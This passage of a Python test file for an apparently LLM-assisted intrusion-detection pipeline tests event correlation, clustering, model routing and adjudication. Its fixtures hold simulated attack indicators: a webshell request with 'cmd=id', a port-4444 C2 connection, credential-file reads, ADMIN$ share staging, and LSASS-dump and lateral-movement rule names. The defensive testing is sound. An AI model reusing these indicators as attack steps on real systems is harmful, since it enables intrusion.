        ev_rdp_1149 = _ev(
            "rdp-1149",
            source_type="win_xml",
            event_type="WinTS:1149",
            action="1149",
            host="srv-02",
            ts=1704100005.0,
            src_ip="10.0.0.10",
            user="admin",
        )
        ev_remote_child = _ev(
            "rem-child",
            host="srv-02",
            ts=1704100010.0,
            image_path=r"C:\Windows\System32\cmd.exe",
            parent_image=r"C:\Windows\PSEXESVC.exe",
            command_line="cmd.exe /c whoami",
            user="admin",
        )
        for ev in (ev_psexec, ev_rdp_1149, ev_remote_child):
            g_lat.events[ev.physical_id] = ev
        g_lat.logins_by_host_src_ip[("srv-02", "10.0.0.10")].append("rdp-1149")
        n_src = ProcessNode(
            key="wks-01:p1",
            host="wks-01",
            image=ev_psexec.image_path,
            command_line=ev_psexec.command_line,
            create_ts=1704100000.0,
            create_ids=["lat-cmd"],
            rule_hits=[CandidateHit("lat-cmd", "universal_rules", "LATERAL_REMOTE_EXEC", 0.92, ("TA0008",), "psexec")],
            is_create_seed=True,
        )
        n_dst = ProcessNode(
            key="srv-02:p2",
            host="srv-02",
            image=ev_remote_child.image_path,
            parent_image=ev_remote_child.parent_image,
            command_line=ev_remote_child.command_line,
            user="admin",
            create_ts=1704100010.0,
            create_ids=["rem-child"],
            is_create_seed=True,
        )
        g_lat.procs = {"wks-01:p1": n_src, "srv-02:p2": n_dst}
        dsu = DisjointSet()
        dsu.find("P:wks-01:p1")
        dsu.find("P:srv-02:p2")
        claimed: set[str] = set()
        lat_logins = _bridge_lateral_movement(
            g_lat,
            {"wks-01:p1", "srv-02:p2"},
            set(),
            {"srv-02": ([1704100010.0], ["srv-02:p2"])},
            {},
            dsu,
            claimed,
        )
        self.assertEqual(dsu.find("P:wks-01:p1"), dsu.find("P:srv-02:p2"))
        self.assertIn("rdp-1149", lat_logins["wks-01:p1"])

        with tempfile.TemporaryDirectory(dir=Path(__file__).resolve().parent) as td_rdp:
            rdp_root = Path(td_rdp)
            rdp_data = rdp_root / "data" / "srv-02"
            rdp_data.mkdir(parents=True, exist_ok=True)
            rdp_xml = (
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
                '<System><Provider Name="Microsoft-Windows-TerminalServices-RemoteConnectionManager"/>'
                '<EventID>1149</EventID><TimeCreated SystemTime="2025-01-01T10:00:05Z"/>'
                '<Channel>Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational</Channel>'
                '<Computer>SRV-02</Computer></System>'
                '<UserData><EventXML xmlns="Event_NS"><Param1>admin</Param1><Param2>CORP</Param2>'
                '<Param3>10.0.0.10</Param3></EventXML></UserData></Event>'
            )
            (rdp_data / "windows_event_rdp.xml").write_text(rdp_xml, encoding="utf-8")
            rdp_idx = rdp_root / "Label_Index.json"
            rdp_idx.write_text(
                json.dumps({"rdp-idx-1": {"filepath": "data/srv-02/windows_event_rdp.xml", "linenumber": 1}}),
                encoding="utf-8",
            )
            g_rdp = ScenarioEntityGraph.build(
                scenario_name="rdp-1149-idx",
                index_path=rdp_idx,
                data_dir=rdp_root / "data",
                baseline=CrossScenarioBaseline(),
            )
            self.assertIn("rdp-idx-1", g_rdp.logins_by_host_src_ip[("srv-02", "10.0.0.10")])

        g_web = ScenarioEntityGraph("web-v24")
        g_web.host_to_ips = {"web-01": {"10.0.0.30"}}
        ev_zhttp = _ev(
            "zh-exploit",
            source_type="zeek_http",
            event_type="zeek:http",
            host="sensor-01",
            ts=1704100000.0,
            src_ip="198.51.100.55",
            dst_ip="10.0.0.30",
            dst_port="80",
            uid="ZHTTP-1",
            url="/upload/shell.php?cmd=id",
        )
        g_web.events["zh-exploit"] = ev_zhttp
        g_web.zeek_by_uid["ZHTTP-1"] = ["zh-exploit"]
        g_web.rule_hits_by_id["zh-exploit"] = [
            CandidateHit("zh-exploit", "universal_rules", "INIT_WEB_EXPLOIT_PAYLOAD", 0.90, ("TA0001",), "webshell")
        ]
        n_sh = ProcessNode(
            key="web-01:sh",
            host="web-01",
            image="/bin/sh",
            parent_image="/usr/sbin/nginx",
            create_ts=1704100002.0,
            create_ids=["sh-1"],
        )
        n_id = ProcessNode(
            key="web-01:id",
            host="web-01",
            image="/usr/bin/whoami",
            parent_image="/bin/sh",
            parent_key="web-01:sh",
            create_ts=1704100003.0,
            create_ids=["id-1"],
            is_create_seed=True,
        )
        g_web.procs = {"web-01:sh": n_sh, "web-01:id": n_id}
        dsu_web = DisjointSet()
        seeds_web = {"web-01:id"}
        claimed_web: set[str] = set()
        _bridge_web_server_children(g_web, seeds_web, {"ZHTTP-1"}, dsu_web, claimed_web)
        self.assertEqual(dsu_web.find("P:web-01:sh"), dsu_web.find("P:web-01:id"))
        self.assertIn("ZHTTP-1", n_id.zeek_uids)
        self.assertIn("zh-exploit", claimed_web)

        g_wit = ScenarioEntityGraph("wit-v24")
        ev_c = _ev("wc1", event_type="eCAR:PROCESS:CREATE", action="CREATE", ts=100.0, image_path="/tmp/loader")
        ev_evtx = _ev("w-evtx", source_type="ecar", event_type="eCAR:FILE:READ", action="READ", ts=105.0, target_path=r"C:\Windows\System32\winevt\Logs\Security.evtx")
        ev_dat = _ev("w-dat", source_type="ecar", event_type="eCAR:FILE:READ", action="READ", ts=106.0, target_path=r"C:\Users\alice\NTUSER.dat")
        ev_log = _ev("w-log", source_type="ecar", event_type="eCAR:FILE:READ", action="READ", ts=107.0, target_path=r"C:\Users\alice\app.log")
        for ev in (ev_c, ev_evtx, ev_dat, ev_log):
            g_wit.events[ev.physical_id] = ev
        g_wit.novelty_scores["w-evtx"] = 0.70
        g_wit.novelty_scores["w-dat"] = 0.70
        g_wit.novelty_scores["w-log"] = 0.70
        zuids: set[str] = set()
        for i in range(30):
            zuid = f"z_{i:03d}"
            zpid = f"zp-{i}"
            zuids.add(zuid)
            g_wit.events[zpid] = _ev(zpid, source_type="zeek_conn", event_type="zeek:conn", ts=100.0 + i, dst_ip="10.0.0.2", dst_port="80", uid=zuid)
            g_wit.zeek_by_uid[zuid] = [zpid]
        zuids.add("z_zzz")
        g_wit.events["zp-high"] = _ev("zp-high", source_type="zeek_conn", event_type="zeek:conn", ts=150.0, dst_ip="198.51.100.77", dst_port="4444", uid="z_zzz")
        g_wit.zeek_by_uid["z_zzz"] = ["zp-high"]
        g_wit.rule_hits_by_id["zp-high"] = [CandidateHit("zp-high", "universal_rules", "C2_SUSPICIOUS_PORT", 0.86, ("TA0011",), "c2")]
        node_wit = ProcessNode(
            key="wks-01:w1",
            host="wks-01",
            image="/tmp/loader",
            create_ts=100.0,
            create_ids=["wc1"],
            action_ids=["w-evtx", "w-dat", "w-log"],
            zeek_uids=zuids,
            has_novel_image=True,
            is_create_seed=True,
        )
        core_ids, amb_ids = classify_process_events(g_wit, node_wit, is_container=False)
        self.assertIn("zp-high", core_ids)
        self.assertIn("w-evtx", core_ids)
        self.assertIn("w-dat", core_ids)
        self.assertIn("w-log", amb_ids)

        g_rank = ScenarioEntityGraph("rank-v24")
        clusters_rank: list[EntityCluster] = []
        for i in range(1, 32):
            cid = f"C{i:03d}"
            pid = f"top-{i}"
            g_rank.events[pid] = _ev(pid, host="a-main", ts=100.0 + i, image_path=f"/usr/bin/top{i}")
            clusters_rank.append(
                EntityCluster(
                    cluster_id=cid,
                    hosts=["a-main"],
                    start_ts=100.0 + i,
                    end_ts=101.0 + i,
                    score=10.0 - i * 0.1,
                    event_ids=[pid],
                    core_witness_ids=[pid],
                    max_rule_score=0.80,
                    modalities=["sysmon"],
                )
            )
        for i in range(20):
            cid = f"C{40 + i:03d}"
            pid = f"lowh-{i}"
            hname = f"a-host-{i:02d}"
            g_rank.events[pid] = _ev(pid, host=hname, ts=200.0 + i, image_path="/usr/bin/svc")
            clusters_rank.append(
                EntityCluster(
                    cluster_id=cid,
                    hosts=[hname],
                    start_ts=200.0 + i,
                    end_ts=201.0 + i,
                    score=1.5 - i * 0.01,
                    event_ids=[pid],
                    core_witness_ids=[pid],
                    max_rule_score=0.0,
                    modalities=["sysmon"],
                )
            )
        g_rank.events["z-hi-pid"] = _ev("z-hi-pid", host="z-host-99", ts=300.0, image_path="/usr/bin/app")
        clusters_rank.append(
            EntityCluster(
                cluster_id="C090",
                hosts=["z-host-99"],
                start_ts=300.0,
                end_ts=301.0,
                score=4.8,
                event_ids=["z-hi-pid"],
                core_witness_ids=["z-hi-pid"],
                max_rule_score=0.82,
                modalities=["sysmon"],
            )
        )
        g_rank.events["lotl-pid"] = _ev("lotl-pid", host="a-main", ts=310.0, image_path=r"C:\Windows\System32\powershell.exe", command_line="powershell.exe whoami")
        clusters_rank.append(
            EntityCluster(
                cluster_id="C091",
                hosts=["a-main"],
                start_ts=310.0,
                end_ts=311.0,
                score=1.25,
                max_novelty=0.65,
                event_ids=["lotl-pid"],
                core_witness_ids=["lotl-pid"],
                max_rule_score=0.0,
                modalities=["sysmon"],
            )
        )
        g_rank.clusters = clusters_rank
        g_rank.cluster_by_id = {c.cluster_id: c for c in clusters_rank}
        picked_rank = select_stratified_clusters(g_rank, max_clusters=40)
        picked_ids = {c.cluster_id for c in picked_rank}
        self.assertIn("C090", picked_ids)
        self.assertIn("C091", picked_ids)

        g_coh = ScenarioEntityGraph("coh-v24")
        g_coh.ip_to_host = {"10.0.0.1": "h-anchor", "10.0.0.2": "h-lat", "10.0.0.3": "h-db"}
        g_coh.host_to_ips = {"h-anchor": {"10.0.0.1"}, "h-lat": {"10.0.0.2"}, "h-db": {"10.0.0.3"}}
        g_coh.events["anc-1"] = _ev("anc-1", host="h-anchor", ts=1000.0, image_path="/tmp/implant")
        g_coh.rule_hits_by_id["anc-1"] = [CandidateHit("anc-1", "universal_rules", "CRED_DUMP_AND_LSASS", 0.95, ("TA0006",), "dump")]
        g_coh.novel_image_ids.add("anc-1")
        g_coh.events["lat-target"] = _ev("lat-target", host="h-lat", ts=1020.0, image_path="/tmp/stage2")
        g_coh.novel_image_ids.add("lat-target")
        g_coh.rule_hits_by_id["lat-target"] = [CandidateHit("lat-target", "universal_rules", "EXEC_TEMP_SHM_BINARY", 0.88, ("TA0002",), "stage2")]
        for i in range(60):
            bg_pid = f"smb-bg-{i}"
            g_coh.events[bg_pid] = _ev(bg_pid, source_type="zeek_conn", event_type="zeek:conn", host="sensor-01", ts=2000.0 + i * 20.0, src_ip="10.0.0.1", dst_ip="10.0.0.2", dst_port="445")
        g_coh.events["smb-hop"] = _ev("smb-hop", source_type="zeek_smb_files", event_type="zeek:smb_files", host="sensor-01", ts=1010.0, src_ip="10.0.0.1", dst_ip="10.0.0.2", dst_port="445", target_path=r"\\10.0.0.2\ADMIN$\stage2.exe")
        g_coh.rule_hits_by_id["smb-hop"] = [CandidateHit("smb-hop", "universal_rules", "LATERAL_SMB_ADMIN_SHARE", 0.88, ("TA0008",), "smb")]
        g_coh.events["db-target"] = _ev("db-target", host="h-db", ts=1030.0, image_path="/usr/sbin/mysqld")
        g_coh.rule_hits_by_id["db-target"] = [CandidateHit("db-target", "universal_rules", "EXEC_WEBSHELL_CHILD", 0.85, ("TA0002",), "db")]
        g_coh.events["db-hop"] = _ev("db-hop", source_type="zeek_mysql", event_type="zeek:mysql", host="sensor-01", ts=1025.0, src_ip="10.0.0.1", dst_ip="10.0.0.3", dst_port="3306")
        kept_coh, pruned_coh = filter_host_cohesion(g_coh, ["anc-1", "lat-target", "db-target"])
        self.assertEqual(pruned_coh, set())
        self.assertEqual(set(kept_coh), {"anc-1", "lat-target", "db-target"})

    def test_pillar4_concurrency_budget_structured_dynamic_tier_and_sim(self) -> None:
        budget = BudgetTracker(max_budget_cny=10.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(
            base_url="http://localhost:9999/v1",
            api_key="k",
            budget=budget,
            max_retries=0,
            max_inflight_requests=12,
        )
        self.assertEqual(client._max_inflight, 12)
        self.assertEqual(client.provider_inflight_limit("glm-5.3"), 6)
        self.assertEqual(client.provider_inflight_limit("deepseek-v4.1-flash"), 6)
        self.assertEqual(client.provider_inflight_limit("hy4"), 6)

        client._shrink_inflight_limit("HTTP 429 rate limit exceeded", model="glm-5.3")
        self.assertEqual(client.provider_inflight_limit("glm-5.3"), 4)
        self.assertEqual(client.provider_inflight_limit("deepseek-v4.1-flash"), 6)
        self.assertEqual(client.provider_inflight_limit("hy4"), 6)
        self.assertEqual(client._max_inflight, 12)

        for _ in range(3):
            client._record_inflight_success("glm-5.3")
        self.assertEqual(client.provider_inflight_limit("glm-5.3"), 4)
        client._record_inflight_success("glm-5.3")
        self.assertEqual(client.provider_inflight_limit("glm-5.3"), 5)

        call_order: list[str] = []
        orig_acquire = client._acquire_inflight_slot
        orig_reserve = budget.reserve

        def _rec_acquire(timeout: float, model: str | None = None) -> bool:
            call_order.append("acquire")
            return orig_acquire(timeout, model=model)

        def _rec_reserve(est_cny: float) -> float:
            call_order.append("reserve")
            return orig_reserve(est_cny)

        http_503 = urllib.error.HTTPError(
            url="http://localhost:9999/v1/chat/completions",
            code=503,
            msg="Service Unavailable",
            hdrs=Message(),
            fp=io.BytesIO(b"upstream busy"),
        )
        with (
            mock.patch.object(client, "_acquire_inflight_slot", side_effect=_rec_acquire),
            mock.patch.object(budget, "reserve", side_effect=_rec_reserve),
            mock.patch("urllib.request.urlopen", side_effect=http_503),
        ):
            client.chat_completion_outcome(
                model="deepseek-v4.1-flash",
                messages=[{"role": "user", "content": "hi"}],
                reasoning_effort="none",
                max_tokens=256,
            )
        self.assertEqual(call_order[:2], ["acquire", "reserve"])

        cfg = PipelineConfig.load()
        models = ["deepseek-v4.1-flash", "glm-5.3", "glm-5.3-flash", "hy4", "hy4-flash"]
        tight_global = BudgetTracker(max_budget_cny=0.04, total_time_limit_seconds=600.0)
        tight_client = OpenAICompatClient(
            base_url="http://localhost:9999/v1",
            api_key="k",
            budget=tight_global,
            max_retries=0,
        )
        router_fit = ModelRouter(client=tight_client, config=cfg, available_models=models)
        big_msgs = [{"role": "user", "content": "x" * 24000}]
        fitted, _ = router_fit.fit_panel_to_budget(
            "adjudicator",
            ["deepseek-v4.1-flash", "glm-5.3", "hy4"],
            [big_msgs, big_msgs, big_msgs],
            budget_cny=5.0,
        )
        self.assertNotIn("glm-5.3", fitted)
        self.assertEqual(len([m for m in fitted if m]), 3)

        fb_budget = BudgetTracker(max_budget_cny=0.20, total_time_limit_seconds=600.0)
        fb_client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=fb_budget, max_retries=0)
        fb_router = ModelRouter(client=fb_client, config=cfg, available_models=models)
        tried_models: list[str] = []

        def _fake_outcome(**kwargs: Any) -> CallOutcome:
            mdl = str(kwargs.get("model") or "")
            tried_models.append(mdl)
            if mdl == "glm-5.3":
                return CallOutcome(response=None, timed_out=False, error="global_budget_exhausted")
            payload = '{"action":"verdict","verdict":"attack","confirmed_clusters":["C001"],"confidence":0.9}'
            return CallOutcome(
                response=LLMResponse(payload, mdl, "none", 10, 10, 0.001, raw_json=json.loads(payload)),
                timed_out=False,
                charged_cny=0.001,
            )

        with mock.patch.object(fb_client, "chat_completion_outcome", side_effect=_fake_outcome):
            res_downgraded = fb_router.call_structured(
                role="adjudicator",
                messages=[{"role": "user", "content": "test"}],
                model="glm-5.3",
                valid_clusters={"C001"},
                allow_fallback=True,
                allow_repair=False,
            )
        self.assertTrue(res_downgraded.ok)
        self.assertEqual(tried_models[0], "glm-5.3")
        self.assertEqual(len(tried_models), 2)
        self.assertIn("flash", tried_models[1])

        val_ev_str = validate_role_output(
            "ta_specialist",
            {"tactics": [{"ta": "TA0002", "evidence": "E1, E2"}]},
            valid_aliases={"E1", "E2"},
        )
        self.assertTrue(val_ev_str.ok)
        self.assertEqual(val_ev_str.normalized["tactics"][0]["evidence_aliases"], ["E1", "E2"])
        self.assertTrue(math.isclose(val_ev_str.normalized["tactics"][0]["confidence"], 0.70))

        val_ev_missing = validate_role_output(
            "ta_specialist",
            {"tactics": [{"ta": "TA0002", "evidence_aliases": ["E99"]}]},
            valid_aliases={"E1"},
        )
        self.assertFalse(val_ev_missing.ok)

        val_dict_conf = validate_role_output(
            "ta_specialist",
            {"tactics": {"TA0002": ["E1"]}},
            valid_aliases={"E1"},
        )
        self.assertTrue(val_dict_conf.ok)
        self.assertTrue(math.isclose(val_dict_conf.normalized["tactics"][0]["confidence"], 0.70))

        rem_counter = [20]
        g_dyn = ScenarioEntityGraph("dyn-tier")
        st_dyn = _make_state(
            g_dyn,
            [],
            global_budget_cny=3.0,
            rem_budget=1.0,
            remaining_scenarios=20,
            remaining_scenarios_fn=lambda: rem_counter[0],
        )
        self.assertEqual(st_dyn.current_remaining_scenarios(), 20)
        tier_20 = st_dyn.refresh_tier()
        rem_counter[0] = 2
        self.assertEqual(st_dyn.current_remaining_scenarios(), 2)
        tier_2 = st_dyn.refresh_tier()
        self.assertGreater(tier_20, tier_2)
        self.assertEqual(tier_2, 1)

        self.assertEqual(_map_five_model_target("triage", "deepseek-v4.1-flash", 0), ("deepseek-v4.1-flash", "none"))
        self.assertEqual(_map_five_model_target("triage", "deepseek-v4.1-flash", 1), ("deepseek-v4.1-flash", "none"))
        self.assertEqual(_map_five_model_target("triage", "hy4", 2), ("hy4-flash", "low"))
        self.assertEqual(_map_five_model_target("ta_specialist", "glm-5.3", 4), ("glm-5.3-flash", "low"))
        self.assertEqual(_map_five_model_target("ta_specialist", "hy4", 2), ("hy4", "none"))
        self.assertEqual(_map_five_model_target("adjudicator_repair", "glm-5.3", 0), ("deepseek-v4.1-flash", "none"))

    def test_pillar5_triage_compactor_challenge_and_adjudicate(self) -> None:
        g_tri = ScenarioEntityGraph("triage-v24")
        c_list: list[EntityCluster] = []
        for idx in range(1, 7):
            cid = f"C{idx:03d}"
            pid = f"tp-{idx}"
            g_tri.events[pid] = _ev(pid, host="wks-01", ts=1704100000.0 + idx * 10.0, image_path=f"/tmp/p{idx}")
            c_list.append(
                EntityCluster(
                    cluster_id=cid,
                    hosts=["wks-01"],
                    start_ts=1704100000.0 + idx * 10.0,
                    end_ts=1704100005.0 + idx * 10.0,
                    score=6.0 - idx * 0.2,
                    event_ids=[pid],
                    core_witness_ids=[pid],
                    max_rule_score=0.90 if idx == 1 else 0.70,
                )
            )
        g_tri.clusters = c_list
        g_tri.cluster_by_id = {c.cluster_id: c for c in c_list}
        st_tri = _make_state(g_tri, c_list, tier=1, rem_budget=0.80)
        assert st_tri.router is not None
        st_tri.router.client._mark_provider_cooling("glm-5.3-flash", seconds=120.0)
        st_tri.router.client._mark_provider_cooling("hy4-flash", seconds=120.0)
        st_tri.router.client._mark_provider_cooling("hy4", seconds=120.0)
        tri_efforts: list[str] = []
        tri_prefixes: list[str] = []
        vote_idx = [0]

        def _fake_triage(**kwargs: Any) -> StructuredCallResult:
            eff = str(kwargs.get("effort_override") or "")
            msgs = kwargs.get("messages") or []
            user_txt = str(msgs[1]["content"]) if len(msgs) >= 2 else ""
            tri_efforts.append(eff)
            tri_prefixes.append(user_txt.split("</TELEMETRY_DATA>")[0] + "</TELEMETRY_DATA>")
            cur = vote_idx[0]
            vote_idx[0] += 1
            confs = ["C001", "C002"] if cur < 2 else ["C001"]
            return StructuredCallResult(
                ok=True,
                data={"verdict": "attack", "confirmed_clusters": confs, "confidence": 0.90},
                response=LLMResponse("{}", "deepseek-v4.1-flash", eff, 10, 10, 0.001),
                model="deepseek-v4.1-flash",
                effort=eff,
                cost_cny=0.001,
            )

        with mock.patch.object(st_tri.router, "call_structured", side_effect=_fake_triage):
            triage_node(st_tri)
        self.assertEqual(len(tri_efforts), 4)
        self.assertEqual(tri_efforts.count("low"), 0)
        self.assertEqual(tri_efforts.count("none"), 4)
        self.assertEqual(len(set(tri_prefixes)), 1)
        self.assertEqual({c.cluster_id for c in st_tri.triage.consensus_clusters}, {"C001", "C002"})

        ledger = InvestigationLedger()
        ledger.add_hypothesis(StepHypothesis(step_id="S1", summary="beacon", core_aliases=["E1"], cluster_ids=["C001"]))
        msgs_cmp = [
            {"role": "system", "content": "sys-fixed"},
            {"role": "user", "content": "<TELEMETRY_DATA>\n" + ("card\n" * 600) + "</TELEMETRY_DATA>"},
            {"role": "assistant", "content": "step1"},
            {"role": "user", "content": "<TOOL_OUTPUT>\n" + ("noise line\n" * 500) + "</TOOL_OUTPUT>"},
            {"role": "assistant", "content": "step2"},
            {"role": "user", "content": "<TOOL_OUTPUT>\nlatest\n</TOOL_OUTPUT>"},
        ]
        compacted = compact_messages(msgs_cmp, ledger=ledger, max_total_chars=5000)
        self.assertEqual(compacted[0], msgs_cmp[0])
        self.assertEqual(compacted[1], msgs_cmp[1])
        self.assertIn("compacted", compacted[3]["content"])
        self.assertLess(len(compacted[3]["content"]), len(msgs_cmp[3]["content"]))
        self.assertLess(
            sum(len(m["content"]) for m in compacted),
            sum(len(m["content"]) for m in msgs_cmp),
        )

        g_ch = ScenarioEntityGraph("ch-v24")
        ev_c1 = _ev("ch-1", host="wks-01", ts=100.0, image_path="/tmp/a")
        ev_c2 = _ev("ch-2", host="wks-02", ts=120.0, image_path="/tmp/b")
        g_ch.events = {"ch-1": ev_c1, "ch-2": ev_c2}
        g_ch.rule_hits_by_id["ch-1"] = [CandidateHit("ch-1", "universal_rules", "EXEC_TEMP_SHM_BINARY", 0.90, ("TA0002",), "a")]
        c_small = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=100.0,
            end_ts=105.0,
            score=7.0,
            event_ids=["ch-1"] + [f"amb-{i}" for i in range(10)],
            core_witness_ids=["ch-1"],
            ambient_ids=[f"amb-{i}" for i in range(10)],
            max_rule_score=0.90,
        )
        c_second = EntityCluster(
            cluster_id="C002",
            hosts=["wks-02"],
            start_ts=120.0,
            end_ts=125.0,
            score=6.0,
            event_ids=["ch-2"],
            core_witness_ids=["ch-2"],
            max_rule_score=0.88,
        )
        g_ch.clusters = [c_small, c_second]
        g_ch.cluster_by_id = {"C001": c_small, "C002": c_second}
        st_no_trig = _make_state(g_ch, [c_small], tier=1, rem_budget=0.80)
        st_no_trig.triage = TriageOutcome(status="attack", attack_votes=4, benign_votes=0, total_valid=4, consensus_clusters=[c_small])
        st_no_trig.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c_small], confidence=0.90)
        self.assertEqual(_detect_challenge_trigger(st_no_trig), "")

        st_shared = _make_state(g_ch, [c_small, c_second], tier=1, rem_budget=0.90)
        st_shared.triage = TriageOutcome(status="attack", attack_votes=4, benign_votes=0, total_valid=4, consensus_clusters=[c_small, c_second])
        st_shared.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c_small, c_second], confidence=0.90)
        self.assertIn("multi_host_proposal", _detect_challenge_trigger(st_shared))

        ch_res = StructuredCallResult(
            ok=True,
            data={"action": "challenge", "verdict": "attack", "confirmed_clusters": ["C001"], "objections": ["drop C002"], "confidence": 0.85},
            response=LLMResponse("{}", "deepseek-v4.1-flash", "low", 10, 10, 0.001),
            model="deepseek-v4.1-flash",
            cost_cny=0.001,
        )
        adj_res = StructuredCallResult(
            ok=True,
            data={"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.90},
            response=LLMResponse("{}", "deepseek-v4.1-flash", "low", 10, 10, 0.001),
            model="deepseek-v4.1-flash",
            cost_cny=0.001,
        )
        with (
            mock.patch("submission_agent.orchestration.cluster_selection.build_auto_baseline_summary", return_value="cached-bl-summary") as mock_bl,
            mock.patch.object(st_shared.router, "call_structured", return_value=ch_res),
        ):
            challenge_node(st_shared)
            self.assertTrue(st_shared.challenge.ran)
            self.assertFalse(st_shared.challenge.conflict)
            self.assertFalse(st_shared.challenge_verdict_conflict)
            self.assertEqual(st_shared.challenge_rejected_cids, ["C002"])
            self.assertEqual(st_shared.cached_baseline_stats, "cached-bl-summary")
            with mock.patch.object(st_shared.router, "call_structured", return_value=adj_res):
                adjudicate_node(st_shared)
            self.assertEqual(mock_bl.call_count, 1)

        g_cas = ScenarioEntityGraph("cascade-v24")
        ev_b_cr = _ev("b-cr", host="wks-01", ts=100.0, proc_pid="777", image_path=r"C:\Apps\helper.exe")
        ev_b_mod = _ev("b-mod", event_type="Sysmon:7", action="7", host="wks-01", ts=101.0, proc_pid="777", image_path=r"C:\Apps\helper.exe", target_path=r"C:\Windows\System32\foo.dll")
        ev_b_term = _ev("b-term", event_type="Sysmon:5", action="5", host="wks-01", ts=105.0, proc_pid="777", image_path=r"C:\Apps\helper.exe")
        ev_b_strong = _ev("b-strong", event_type="Sysmon:10", action="10", host="wks-01", ts=102.0, proc_pid="777", image_path=r"C:\Apps\helper.exe")
        ev_atk_cr = _ev("a-cr", host="wks-01", ts=200.0, proc_pid="888", image_path=r"C:\Users\Public\implant.exe")
        ev_atk_dll_early = _ev("a-dll-1s", event_type="Sysmon:7", action="7", host="wks-01", ts=201.2, proc_pid="888", image_path=r"C:\Users\Public\implant.exe", target_path=r"C:\Windows\System32\rpcrt4.dll")
        ev_atk_dll_late = _ev("a-dll-9s", event_type="Sysmon:7", action="7", host="wks-01", ts=209.0, proc_pid="888", image_path=r"C:\Users\Public\implant.exe", target_path=r"C:\Windows\System32\wininet.dll")
        for ev in (ev_b_cr, ev_b_mod, ev_b_term, ev_b_strong, ev_atk_cr, ev_atk_dll_early, ev_atk_dll_late):
            g_cas.events[ev.physical_id] = ev
        g_cas.rule_hits_by_id["b-strong"] = [CandidateHit("b-strong", "universal_rules", "CRED_LSASS_ACCESS", 0.93, ("TA0006",), "lsass")]
        p_byst = ProcessNode(
            key="wks-01:byst",
            host="wks-01",
            pid="777",
            image=r"C:\Apps\helper.exe",
            create_ts=100.0,
            create_ids=["b-cr"],
            term_ids=["b-term"],
            module_events=[ev_b_mod],
            action_ids=["b-strong"],
            has_novel_image=True,
        )
        p_atk = ProcessNode(
            key="wks-01:atk",
            host="wks-01",
            pid="888",
            image=r"C:\Users\Public\implant.exe",
            create_ts=200.0,
            create_ids=["a-cr"],
            module_events=[ev_atk_dll_early, ev_atk_dll_late],
            has_novel_image=True,
            is_create_seed=True,
        )
        g_cas.procs = {"wks-01:byst": p_byst, "wks-01:atk": p_atk}
        c_cas = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=100.0,
            end_ts=210.0,
            score=7.0,
            process_keys=["wks-01:byst", "wks-01:atk"],
            event_ids=["b-cr", "b-mod", "b-term", "b-strong", "a-cr", "a-dll-1s", "a-dll-9s"],
            core_witness_ids=["b-cr", "b-mod", "b-term", "b-strong", "a-cr", "a-dll-1s", "a-dll-9s"],
            max_rule_score=0.93,
            has_novel_image=True,
        )
        cascaded = _cascade_bystander_exclusions(g_cas, [c_cas], {"b-cr"})
        self.assertIn("b-mod", cascaded)
        self.assertIn("b-term", cascaded)
        self.assertNotIn("b-strong", cascaded)
        prot = _collect_protected_lifecycle_ids(g_cas, [c_cas], excluded_pids=cascaded)
        self.assertNotIn("b-cr", prot)
        self.assertNotIn("b-term", prot)
        self.assertIn("a-dll-1s", prot)
        self.assertNotIn("a-dll-9s", prot)

        g_ov = ScenarioEntityGraph("ov-180")
        ov_pids: list[str] = []
        for i in range(195):
            pid = f"ov-{i:03d}"
            ov_pids.append(pid)
            if i == 0:
                g_ov.events[pid] = _ev(pid, host="wks-01", ts=1000.0, proc_pid="100", image_path="/tmp/implant")
                g_ov.rule_hits_by_id[pid] = [CandidateHit(pid, "universal_rules", "EXEC_TEMP_SHM_BINARY", 0.90, ("TA0002",), "imp")]
                g_ov.novel_image_ids.add(pid)
            elif i == 194:
                g_ov.events[pid] = _ev(pid, source_type="ecar", event_type="eCAR:FILE:READ", action="READ", host="wks-01", ts=1000.0 + i, proc_pid="999", target_path="/var/lib/misc.txt")
            else:
                g_ov.events[pid] = _ev(pid, source_type="ecar", event_type="eCAR:FILE:READ", action="READ", host="wks-01", ts=1000.0 + i, proc_pid="500", target_path=f"/var/lib/f{i}.txt")
        c_ov = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=1000.0,
            end_ts=1200.0,
            score=7.0,
            event_ids=ov_pids,
            core_witness_ids=ov_pids,
            max_rule_score=0.90,
            has_novel_image=True,
        )
        g_ov.clusters = [c_ov]
        g_ov.cluster_by_id = {"C001": c_ov}
        st_ov = _make_state(g_ov, [c_ov], tier=1, rem_budget=0.80)
        st_ov.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c_ov], confidence=0.90)
        with mock.patch.object(st_ov.router, "call_structured", return_value=adj_res):
            adjudicate_node(st_ov)
        self.assertEqual(len(st_ov.visible_adjudicator_pids), 180)
        self.assertIn("ov-000", st_ov.final_confirmed_ids)
        self.assertNotIn("ov-194", st_ov.final_confirmed_ids)

        g_split = ScenarioEntityGraph("split-1v1")
        g_split.events["sp1"] = _ev("sp1", host="wks-01", ts=1000.0, image_path="/usr/bin/curl")
        c_sp = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=1000.0,
            end_ts=1005.0,
            score=2.5,
            event_ids=["sp1"],
            core_witness_ids=["sp1"],
            max_rule_score=0.0,
        )
        g_split.clusters = [c_sp]
        g_split.cluster_by_id = {"C001": c_sp}
        st_sp = _make_state(g_split, [c_sp], tier=2, rem_budget=0.05)
        st_sp.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c_sp], confidence=0.70)

        def _vote_1v1(**kwargs: Any) -> StructuredCallResult:
            mdl = str(kwargs.get("model") or "")
            if kwargs.get("log_role") == "adjudicator_tiebreak":
                return StructuredCallResult(ok=False, model=mdl, error="timeout")
            if mdl == "deepseek-v4.1-flash":
                return StructuredCallResult(
                    ok=True,
                    data={"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.80},
                    response=LLMResponse("{}", mdl, "low", 10, 10, 0.001),
                    model=mdl,
                    cost_cny=0.001,
                )
            return StructuredCallResult(
